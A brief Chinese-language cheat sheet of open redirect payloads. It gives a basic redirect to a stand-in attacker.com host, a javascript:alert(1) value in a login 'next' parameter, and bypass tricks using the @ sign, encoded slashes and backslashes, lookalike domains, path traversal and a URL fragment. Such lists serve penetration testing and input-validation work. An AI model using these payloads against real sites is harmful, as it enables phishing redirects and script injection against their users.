# 开放重定向

## 1. 基础重定向

```text
/redirect?url=http://attacker.com
/login?next=javascript:alert(1)
```

## 2. 绕过技术

### @绕过

```text
http://target.com@attacker.com
```

### 编码绕过

```text
http://target.com%2f@attacker.com
http://target.com%5c@attacker.com
```

### 混淆绕过

```text
http://target.com.attacker.com
http://attacker.com.target.com
```

### 路径遍历

```text
/redirect?url=../internal
```

### 特殊字符

```text
http://target.com/redirect?url=http://attacker.com#target.com
```
